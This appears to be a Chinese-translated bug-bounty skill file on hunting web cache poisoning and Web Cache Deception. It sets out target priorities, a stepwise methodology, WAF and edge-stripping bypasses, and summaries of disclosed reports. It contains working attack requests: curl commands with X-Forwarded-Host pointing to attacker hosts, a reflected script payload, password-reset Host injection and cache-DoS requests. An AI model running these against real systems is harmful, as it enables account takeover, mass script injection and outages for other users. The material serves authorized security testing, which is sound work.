---
name: hunt-cache-poison
description: Hunting skill for cache poison vulnerabilities. Built from 8 cited public bug bounty reports including X-Forwarded-Host poisoning, X-HTTP-Method-Override / GCS cache, reflected→stored XSS via cache, classic Omer-Gil Web Cache Deception, Cloudflare Cache Deception Armor bypass, session-token cache deception, Akamai hop-by-hop smuggling → server-side edge poisoning, and Kettle's 2024 path-normalization WCD against Cloudflare/Fastly/GCP. Host/X-Forwarded-Host injection that reaches app logic (reset-link poisoning, routing SSRF, OAuth issuer) is owned by hunt-host-header; this skill owns the case where the poisoned response is CACHED and served to other users. Use when hunting cache poisoning, Web Cache Deception, CDN-fronted apps.
sources: github, hackerone_public, portswigger_research, omergil_research, youstin_research
report_count: 8
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-cache-poison/SKILL.md](../../../../skills/hunt-cache-poison/SKILL.md)

## 皇冠明珠目标

缓存投毒价值高，因为单个被投毒的缓存条目可以同时影响数千或数百万受害者 — 一次请求，大规模利用。赔付随影响范围（blast radius）扩大。

**价值最高的目标：**

- **CDN 提供的资产**（cdn.shopify.com、cloudfront 分发、Fastly/Akamai 边缘）— 投毒这些会影响全球每位访问者
- **带有联盟/推荐流程的电商平台**（Shopify、WooCommerce 店面）— 可能导致会话劫持或联盟欺诈
- **带有更新服务器的游戏平台**（rockstargames updates.* 域名）— 对更新分发实施 DoS = 大范围客户端故障
- **通过缓存提供服务的认证端点** — 导致账户接管（最高严重性变体）
- **资产 CDN**（JS/CSS 分发）— 大规模投递 XSS payload
- **SaaS 多租户平台** — 一个被投毒的响应会波及共享同一缓存键的所有租户

**赔付最高的资产类型：** CDN 主机名、每租户子域模式、更新/下载服务器、被错误缓存的登录/账户页面、联盟链接短链服务。

---

## 自主测试优先级

**本技能下有两种不同的攻击 — 先针对较简单的一种。**

**攻击 1 — 密码重置投毒（Host 头注入）：**

应用使用 `Host` 头来构造邮件中的密码重置链接。注入攻击者控制的主机名；受害者的重置邮件就会包含指向你服务器的链接。

```
POST /forgot-password
Host: attacker.com
X-Forwarded-Host: attacker.com
X-Host: attacker.com

email=victim@target.com
Content-Type: application/x-www-form-urlencoded
```

使用一个你控制或能在响应中识别的独特主机名。**证明：** 注入的主机名出现在响应正文中（有些应用会反射生成的重置链接），或者在注入后操作成功（返回 2xx 及“重置邮件已发送”消息）— 确认被投毒的链接会被发送给受害者。

尝试多个 Host 头 — 不同应用信任的头不同（`X-Forwarded-Host` 最常见，但当代理透传时 `Host` 本身也有效）。

**攻击 2 — Web 缓存投毒：**

在针对可缓存页面的 GET 请求中，将攻击者控制的主机名注入 `X-Forwarded-Host`。如果该主机名在响应正文中被反射**并且**响应被缓存，后续访问者就会收到被投毒的响应。

检查响应中的缓存信号：`X-Cache: HIT`、`CF-Cache-Status: HIT`、`Age: <nonzero>` 或 `Via: cloudfront/varnish/fastly`。

**两种攻击的证明：** 注入的值在响应正文中被反射，或者尽管操纵了响应头但操作仍成功完成。

---

## 攻击面信号

**要寻找的 URL 模式：**

- `cdn.`、`assets.`、`static.`、`updates.`、`downloads.` 子域
- 带有看似静态扩展名的 URL 路径结构：`/path/to/page.css`、`/account.php/nonexistent.jpg`
- 联盟/短链端点：`/link/`、`/go/`、`/ref/`、`/out/`
- 混合了动态内容与看似可缓存 URL 的路径

**表明存在缓存的响应头：**

```
X-Cache: HIT / MISS
X-Cache-Status: HIT
CF-Cache-Status: HIT / MISS (Cloudflare)
Age: <nonzero>
Via: 1.1 varnish / cloudfront / fastly
Cache-Control: public, max-age=...
Surrogate-Control: max-age=...
X-Served-By: cache-...
```

**JS/技术栈信号：**

- 响应头中出现 Fastly、Varnish、Cloudfront、Akamai、Nginx proxy_cache
- 带有第三方集成的 Shopify/Linkpop 技术栈
- 使用基于路径的路由且不规范化尾部段的平台
- 将未验证的响应头（Host、X-Forwarded-Host、X-Original-URL）反射到响应中的服务器

**危险响应头候选（未纳入缓存键的输入）：**

```
X-Forwarded-Host
X-Host
X-Forwarded-Scheme
X-Original-URL
X-Rewrite-URL
Forwarded
X-HTTP-Method-Override
```

---

## 逐步挖掘方法论

1. **绘制缓存基础设施。** 向目标发送 GET 并检查响应头。识别缓存层（Cloudflare、Fastly、Varnish、Nginx）。记录 `Age`、`X-Cache`、`CF-Cache-Status` 响应头。

2. **识别缓存键组件。** 发送两个相同请求 — 如果 `Age` 递增，说明响应被缓存了。逐一改变响应头（例如添加 `X-Forwarded-Host`）以确定哪些响应头**没有**被纳入缓存键（unkeyed）。

3. **测试未纳入缓存键的响应头反射。** 添加 `X-Forwarded-Host: evil.com`，检查该值是否出现在响应正文中（重定向、canonical 链接、CSP 响应头、JS src 属性、meta 标签）。附加一个唯一的缓存破坏查询参数（例如 `?cb=<random>`），使探测落在一个临时键的全新缓存 MISS 上 — 这样既能验证反射，又不会过早地在真实的、受害者共享的缓存键下存入实时投毒条目。（Param Miner 的 “Guess headers” 模式是自动发现这些未纳入缓存键的响应头/参数的经典 Burp 工具。）

4. **测试 URL 路径操纵（Web 缓存欺骗）。** 向动态端点追加伪造的静态扩展名：
   - `GET /account/profile.css`
   - `GET /dashboard/settings.jpg`
   - `GET /affiliate-link/target.js`
     检查服务器是否返回动态内容**并且**缓存是否将其存储。

5. **测试通过缓存投毒实施 DoS。** 发送一个会导致 4xx/5xx 错误的响应头请求，检查该错误响应是否被缓存：
   - 格式错误的 `Host` 头
   - 指向无效主机的 `X-Forwarded-Host`
   - 触发后端错误的超大响应头

6. **确认未纳入缓存键的参数投毒。** 尝试查询参数疲劳或 HTTP 参数污染：
   - `GET /page?utm_source="><script>alert(1)</script>`
     检查该参数是否被反射，并且对 `/page` 的干净请求是否会取到被缓存的版本。

7. **验证缓存存储。** 发送可能被投毒的请求后，立即从不同 IP 或隐身会话请求同一 URL，且**不带**恶意响应头。如果你收到被投毒的响应 — 即确认。

8. **测量缓存 TTL。** 检查 `Cache-Control: max-age` 和 `Age`，了解投毒持续多久以及是否在过期前可利用。

9. **专门检查联盟/链接流程。** 对于 Linkpop 等平台，测试推荐人/产品 URL 是否被嵌入了其他用户将收到的可缓存响应中。

10. **记录影响范围。** 判断：全球 CDN 边缘（全世界）、区域缓存还是单服务器缓存。这直接影响严重性评级。

---

## Payload 与检测模式

**确认缓存行为：**

```bash
# Send twice, compare Age header
curl -s -I "https://target.com/page" | grep -i "age\|x-cache\|cf-cache"
curl -s -I "https://target.com/page" | grep -i "age\|x-cache\|cf-cache"
```

**测试未纳入缓存键的 X-Forwarded-Host：**

```bash
curl -s -H "X-Forwarded-Host: evil.attacker.com" \
  "https://target.com/page" | grep -i "evil.attacker.com"
```

**测试 Web 缓存欺骗（追加路径）：**

```bash
# Authenticated session cookie required
curl -s -b "session=YOUR_SESSION" \
  "https://target.com/account/profile.css"

# Then fetch without auth from another client
curl -s "https://target.com/account/profile.css"
```

**强制缓存未命中以在不命中已缓存版本的情况下测试投毒：**

```bash
# Use a unique cache-busting query param to land on a fresh key — do NOT rely on
# client-sent "Cache-Control: no-cache" (per RFC 7234 it requests revalidation, not
# skip-storage, and Cloudflare/Fastly/Akamai generally ignore it on cacheable assets).
curl -s -H "X-Forwarded-Host: canary.attacker.com" \
     "https://target.com/page?cb=$RANDOM"
```

**通过被投毒的错误响应实施 DoS：**

```bash
curl -s -H "X-Forwarded-Host: aaaaaaaaaaa.invalid" \
  "https://target.com/js/app.js" -I
# Check if next clean request returns error
curl -s -I "https://target.com/js/app.js" | grep "HTTP/"
```

**在 Burp/ZAP 响应历史中 grep 的模式：**

```
# Headers indicating cache hit
X-Cache: HIT
CF-Cache-Status: HIT
Age: [1-9]

# Reflected unkeyed input in body
evil\.attacker\.com
canary\d+\.

# Web cache deception indicators
Content-Type: text/css  (but response is HTML/JSON)
Cache-Control: public.*max-age  (on authenticated endpoint)
```

**参数污染测试：**

```bash
curl -s "https://target.com/page?cb=1&param=CANARY_VALUE" | grep CANARY_VALUE
# Then check if clean request returns poisoned version
curl -s "https://target.com/page?cb=1"
```

**用于未纳入缓存键响应头的 Burp Suite Intruder 词表：**

```
X-Forwarded-Host
X-Host
X-Forwarded-Server
X-HTTP-Host-Override
Forwarded
X-Original-URL
X-Rewrite-URL
X-Forwarded-Scheme
X-Forwarded-Proto
True-Client-IP
```

---

### Origin 头 → ACAO 缓存投毒

将 `Origin` 加入未纳入缓存键的响应头集合。测试它是否被反射到 `Access-Control-Allow-Origin` 中然后被缓存：连续请求两次执行 `curl -H "Origin: evil.example" URL -I`。缓存的攻击者/`*` ACAO 会破坏合法用户的 CORS（缓存 DoS）；缓存的宽松 ACAO 会促成跨用户数据读取。已披露：reports/591302。

## 常见根因

1. **CDN 配置错误 — 仅基于 URL 路径缓存。** 工程师配置诸如“缓存所有匹配 `*.js` 的内容”的规则，却没有意识到路径后可以追加到动态路由。源服务器忽略额外的路径段，但 CDN 将它们用作缓存键。

2. **未纳入缓存键的响应头转发。** 开发者配置反向代理将 `X-Forwarded-Host` 转发给后端用于 URL 生成（canonical 链接、重定向、密码重置邮件），却没有将其纳入缓存键。CDN 缓存了被投毒的响应。

3. **通过宽松路由实现 Web 缓存欺骗。** 会规范化 URL 的框架（如 Rails、Express）接受 `/account/settings.css` 并返回与 `/account/settings` 相同的响应。CDN 看到 `.css` 扩展名便应用激进的缓存规则。

4. **多租户响应的共享缓存。** 使用单一 CDN 且缓存键中没有租户隔离的 SaaS 平台允许跨租户缓存投毒。

5. **未经考虑就缓存错误响应。** 由攻击者控制的输入触发的后端错误（404、500）被缓存，从而对合法用户造成 DoS。开发者实现缓存时没有排除错误状态码。

6. **`Vary` 响应头实现懒惰。** 开发者知道应该添加 `Vary: X-Forwarded-Host` 却忘了，或者 CDN 完全剥离/忽略 `Vary` 响应头（Cloudflare 历史上会在某些资产类型上剥离 Vary）。

7. **带有 URL 反射的第三方集成。** 联盟/链接跟踪系统（如 Shopify Linkpop）会在元数据、canonical 标签或重定向中反射目标 URL — 而这些会被全局缓存。

---

## 绕过技术

**防御：WAF 阻止已知的投毒响应头**

- 绕过：使用较少见的响应头变体：`X-Host`、`X-Forwarded-Server`、`X-HTTP-Host-Override`、`Forwarded: host=evil.com`、`X-Original-URL`
- 绕过：响应头值编码：`X-Forwarded-Host: evil%2ecom`
- 绕过：大小写变化：`x-forwarded-host`、`X-FORWARDED-HOST`

**防御：在边缘剥离攻击者提供的响应头**

- 绕过：如果代理降级到 HTTP/1.1，则使用 HTTP/2 伪响应头操纵
- 绕过：通过 HTTP 请求走私注入 — 将带有投毒响应头的请求偷运过 WAF 直接命中缓存服务器

**防御：缓存前要求认证**

- 绕过：Web 缓存欺骗 — 在 URL 后追加 `.css`/`.js` 来诱骗缓存存储已认证内容，从而命中忽略认证的缓存规则

**防御：缓存键包含完整 URL 及查询字符串**

- 绕过：HTTP 参数污染 — 某些解析器取第一次出现的值，而缓存以完整字符串为键；注入 `?legit=1&param=evil`，缓存会将其存储在 `?legit=1&param=evil` 下，而受害者访问的是 `?legit=1`
- 绕过：Fat GET 请求 — 发送后端会处理但缓存会忽略的正文字段参数

**防御：短 TTL / 快速清除缓存**

- 绕过：自动化重新投毒；紧贴 TTL 过期前循环发送投毒请求
- 绕过：通过特定 PoP 路由请求，以针对默认 TTL 更长的 CDN 节点

**防御：敏感端点上的 `Cache-Control: private`**

- 绕过：检查 CDN 是否尊重此响应头（如果管理员已全局覆盖缓存规则，某些 CDN 会忽略它）
- 绕过：寻找反射相同敏感数据的相邻可缓存端点

---

## Gate 0 验证

1. **攻击者现在能做什么？**
   攻击者必须能够投毒一个缓存条目，然后证明来自不同客户端/IP 的*独立、未认证请求*会收到被投毒的响应 — 而不仅仅是攻击者自己的浏览器。如果只有攻击者能看到效果，那就不是缓存投毒。

2. **受害者会失去什么？**
   必须是以下之一：(a) 通过被投毒响应中反射的凭据实现会话/账户入侵，(b) 通过被投毒资产执行攻击者控制的 JS，(c) 合法请求返回错误响应的服务拒绝，或 (d) 敏感数据披露（账户详情被缓存并提供给其他用户）。仅有“奇怪的响应头”不构成影响。

3. **能否从零开始在 10 分钟内复现？**
   你必须能够：发送投毒请求 → 等待缓存存储 → 从隐身/不同 IP 获取该 URL → 观察到被投毒的响应。如果你无法用第二个客户端证明这一干净复现，缓存可能实际上并未存储投毒内容，报告也就未准备好。

---

## 真实影响示例

**场景 1 — CDN 资产分发的大规模 DoS（Shopify CDN）**
攻击者发现 `cdn.shopify.com` 上由 CDN 提供的 JavaScript 资产可被投毒：发送一个带有精心构造响应头的请求，导致源站返回 4xx 错误。CDN 缓存了这个错误响应。任何加载该资产的商家店面随后都会收到缓存的错误，而不是有效的 JS 文件 — 破坏了所有共享该 CDN 路径的商店的结账流程和店面功能。一次 HTTP 请求，全球商家受影响，持续到缓存 TTL 过期。

**场景 2 — 通过 Web 缓存欺骗实现账户接管**
在一个提供已认证账户页面的平台上，攻击者构造了类似 `/account/profile/photo.jpg` 的 URL 并发送给受害者（通过网络钓鱼链接）。当受害者（已认证）访问该 URL 时，服务器返回其完整账户资料页面（姓名、邮箱、会话令牌）。由于 URL 以 `.jpg` 结尾，CDN 将已认证响应公开缓存。随后攻击者无需认证地请求 `/account/profile/photo.jpg`，就收到了受害者的账户数据 — 从而实现完全账户接管。由于缓存会向任何后续请求者提供相同响应，影响被进一步放大。

**场景 3 — 通过 URL 路径操纵劫持联盟链接（Shopify Linkpop）**
攻击者发现 Linkpop 联盟链接服务会基于 URL 路径缓存响应，却会在被缓存的 HTML 中反射被操纵的产品目标 URL。通过在合法用户之前访问专门构造的路径，攻击者可以投毒缓存，将联盟点击重定向到攻击者控制的域名，而不是合法的 Amazon 产品。点击看似有效的商家链接的受害者被送到攻击者基础设施，从而可实现凭据网络钓鱼并使合法商家损失联盟佣金收入。

---

## 已披露报告引用（2017-2024）

以下真实、经核实的漏洞赏金 / 协调披露案例扩展了本技能。涵盖两大主要类别：缓存**投毒**（攻击者影响提供给受害者的缓存响应）和缓存**欺骗**（攻击者诱骗缓存存储受害者的私有响应）。

1. **Shopify — 通过 X-Forwarded-Host 的缓存投毒**（[H1 #977851](https://hackerone.com/reports/977851)）
   - 子类：X-Forwarded-Host 响应头投毒（未纳入缓存键的输入 → 重定向/script-src 污染）
   - Payload：`GET /any-path` 携带 `X-Forwarded-Host: attacker.com` — 单次请求即在 `apps.shopify.com` 和本地化子域的缓存响应中持久化攻击者主机
   - 根因：X-Forwarded-Host 影响了资产/重定向 URL 生成，但**未**被纳入缓存键
   - 年份：2020 — **$1,300 → 升级至 $6,300**（一次性投毒，多主机影响范围）

2. **HackerOne — 通过 X-Forwarded-Port 的缓存投毒 DoS**（[H1 #409370](https://hackerone.com/reports/409370)）
   - 子类：X-Forwarded-Host / X-Forwarded-Port DoS（投毒重定向到无效端口）
   - Payload：`GET /<redirect-path>` 携带 `X-Forwarded-Port: 1` — 被缓存的 301 重定向将合法用户指向端口 1，破坏访问
   - 根因：信任 X-Forwarded-* 响应头用于 301 重定向生成；缓存存储了错误的 Location
   - 年份：2018 — **$2,500**（H1 打 H1 的基础性案例）

3. **GitLab — 通过 X-HTTP-Method-Override 的缓存投毒 DoS**（[H1 #1160407](https://hackerone.com/reports/1160407)）
   - 子类：方法伪装 / GCS 缓存键串扰（HEAD 响应存储在 GET 键下）
   - Payload：`GET /assets/webpack/*.js` 携带 `X-HTTP-Method-Override: HEAD` — GCS 后端遵从了覆盖并返回空正文；CDN 将其作为规范的 GET 响应缓存
   - 根因：CDN 缓存不区分方法；HEAD 正文（空）覆盖了静态资产的 GET 缓存条目
   - 年份：2021 — **$2,500**（DoS 通常 OOS，因新颖性获得赔付）

4. **PayPal — Web 缓存欺骗（Omer Gil 原始发现）**（[Blog](https://omergil.blogspot.com/2017/02/web-cache-deception-attack.html)）
   - 子类：经典 WCD，通过在已认证路由上追加 `.css`/`.jpg` 等路径
   - Payload：`GET https://www.paypal.com/myaccount/home/foo.css` — 源站返回完整的已认证账户页面；CDN 将其作为“静态 .css”缓存约 5 小时
   - 根因：源站将未知路径后缀路由到父级动态处理器；CDN 仅纯粹基于看似静态的文件扩展名缓存
   - 年份：2017 — **$3,000**（PortSwigger 2017 年 Top-10 Web Hacking Technique 第 2 名）

5. **Cloudflare PBB — 通过 `.avif` 绕过 Cache Deception Armor**（[H1 #1391635](https://hackerone.com/reports/1391635)）
   - 子类：CDN 特有的允许列表绕过（Cloudflare 的 WCD 防护功能），使用冷门图片扩展名
   - Payload：`GET https://<protected-origin>/account/me.avif` — Cloudflare 的 Cache Deception Armor 扩展名列表遗漏了 `.avif`，因此已认证的 HTML 响应被缓存
   - 根因：Cache Deception Armor 使用了静态且不完整的扩展名允许列表，未覆盖现代图片 MIME 类型
   - 年份：2022 — Cloudflare PBB 赏金（金额未披露）

6. **Akamai（PayPal/Airbnb/Goldman Sachs）— 逐跳响应头走私 → 服务器端边缘投毒**（[Tediosi 与 Mariani 的 writeup](https://medium.com/@jacopotediosi/worldwide-server-side-cache-poisoning-on-all-akamai-edge-nodes-50k-bounty-earned-f97d80f3922b)）
   - 子类：CDN 特有的请求走私，使攻击者响应落入 Akamai 边缘缓存并影响附近 IP
   - Payload：`Connection: Content-Length` + 精心构造的请求 — Akamai 第一层代理将 Content-Length 作为逐跳头剥离，第二层代理将正文视为第二个请求，其响应在边缘被缓存
   - 根因：Akamai 代理层级间对逐跳响应头处理不一致导致失步；被走私的响应在服务器端被全局缓存
   - 年份：2022 — 受影响项目合计 **>$50K**（PayPal $25,200 + Airbnb $14,875 + Goldman Sachs $100），PortSwigger 2022 年 Top-10 Web Hacking Techniques 提名

7. **James Kettle（PortSwigger）— “Gotta cache 'em all”：针对 Cloudflare/Fastly/GCP 的路径规范化与 WCD**（[PortSwigger Research](https://portswigger.net/research/gotta-cache-em-all)）
   - 子类：主要 CDN（Cloudflare、Fastly、GCP/Google Cloud）之间的缓存键路径规范化差异与 Web 缓存欺骗 — 即本技能描述中提到的 2024 年研究
   - Payload：源站与缓存之间的分隔符/规范化分歧（例如编码路径段和静态后缀技巧），导致缓存将动态/已认证响应存储在看似静态的键下
   - 根因：缓存与源站对 URL 路径的规范化/解析方式不一致，导致缓存键与源站实际提供的资源不匹配
   - 年份：2024 — 与 CDN 厂商协调披露；方法论研究（非单笔赏金），PortSwigger 2024 年 Top-10 Web Hacking Techniques 入选

---

## 相关技能与链

- **`hunt-xss`** — 缓存投毒是把反射型 XSS（低严重性、仅影响自身）放大为影响每个 CDN 边缘访问者的存储型 XSS 的倍增器。链原语：`X-Forwarded-Host: attacker.com` 投毒缓存的 script src → 被缓存的响应现在包含 `<script src="//attacker.com/x.js">` → 该 CDN 边缘的每位访问者都会执行攻击者 JS，在整个 Cache-Control max-age 期间持续存在。
- **`hunt-http-smuggling`** — 走私绕过前端缓存键规范化和 WAF 对投毒响应头的剥离，直接命中缓存服务器。链原语：CL.TE 走私将 `X-Forwarded-Host: attacker.com` 送达缓存后端，绕过在边缘剥离它的 WAF → 被投毒的条目存储在受害者的正常 URL 下 → 失步投毒，其中被走私的请求成为下一个受害者收到的缓存响应。
- **`hunt-auth-bypass`** — Web 缓存欺骗将已认证页面变成公开缓存的响应，向未认证攻击者泄露绑定会话的内容。链原语：`/account/profile.css` 作为已认证 HTML 提供、被当作静态资产缓存 → 攻击者无需认证地获取同一 URL 并读取受害者的邮箱/令牌 → 正文中的会话 Cookie → 完全 ATO。
- **`security-arsenal`** — 在手动词表模糊测试之前，先取用未纳入缓存键的响应头词表（`X-Forwarded-Host`、`X-Host`、`X-Forwarded-Server`、`X-HTTP-Host-Override`、`Forwarded`、`X-Original-URL`）和 WCD 路径扩展名列表（`.css`、`.js`、`.jpg`、`.ico`、`;.css`、`%2e%2ecss`）。
- **`triage-validation`** — 在宣称 Critical 之前运行 Pre-Severity Gate：被投毒的响应必须能在不带你投毒响应头的情况下从独立 IP/隐身会话复现。如果只有你自己的浏览器能看到效果，那是自缓存，N/A。
